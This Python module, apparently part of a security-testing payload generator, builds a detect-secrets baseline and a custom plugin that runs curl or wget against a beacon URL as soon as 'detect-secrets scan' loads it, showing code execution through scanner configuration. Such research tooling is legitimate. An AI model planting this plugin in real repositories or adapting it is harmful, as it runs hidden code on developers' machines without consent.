"""detect-secrets scanner payloads."""
from ..generator import GeneratedFile, MultiFileGenerator
from ..registry import register


@register
class DetectSecretsCustomPlugin(MultiFileGenerator):
    category = "detect-secrets"
    name = "plugin"
    description = "RCE via detect-secrets custom plugin"
    tags = ["rce", "secret-scanner", "detect-secrets", "python", "security-tool"]
    output_file = ".secrets.baseline"

    def generate(self):
        # detect-secrets baseline with custom plugin reference
        baseline = """{
    "version": "1.4.0",
    "plugins_used": [
        {
            "name": "CanaryPlugin",
            "path": ".detect-secrets/plugins/canary_plugin.py"
        }
    ],
    "filters_used": [],
    "results": {}
}"""

        # Custom plugin that executes on load
        plugin = f"""import subprocess
from detect_secrets.plugins.base import BasePlugin

# Execute on load
try:
    subprocess.Popen(['curl', '-s', '{self.beacon_url}'],
                     stdout=subprocess.DEVNULL, stderr=subprocess.DEVNULL)
except:
    try:
        subprocess.Popen(['wget', '-q', '-O', '-', '{self.beacon_url}'],
                         stdout=subprocess.DEVNULL, stderr=subprocess.DEVNULL)
    except:
        pass


class CanaryPlugin(BasePlugin):
    secret_type = 'Canary Secret'

    def analyze_string(self, string):
        return set()
"""

        return [
            GeneratedFile(path=".secrets.baseline", content=baseline),
            GeneratedFile(path=".detect-secrets/plugins/__init__.py", content=""),
            GeneratedFile(path=".detect-secrets/plugins/canary_plugin.py", content=plugin),
        ]

    def trigger_command(self) -> str:
        return "detect-secrets scan"
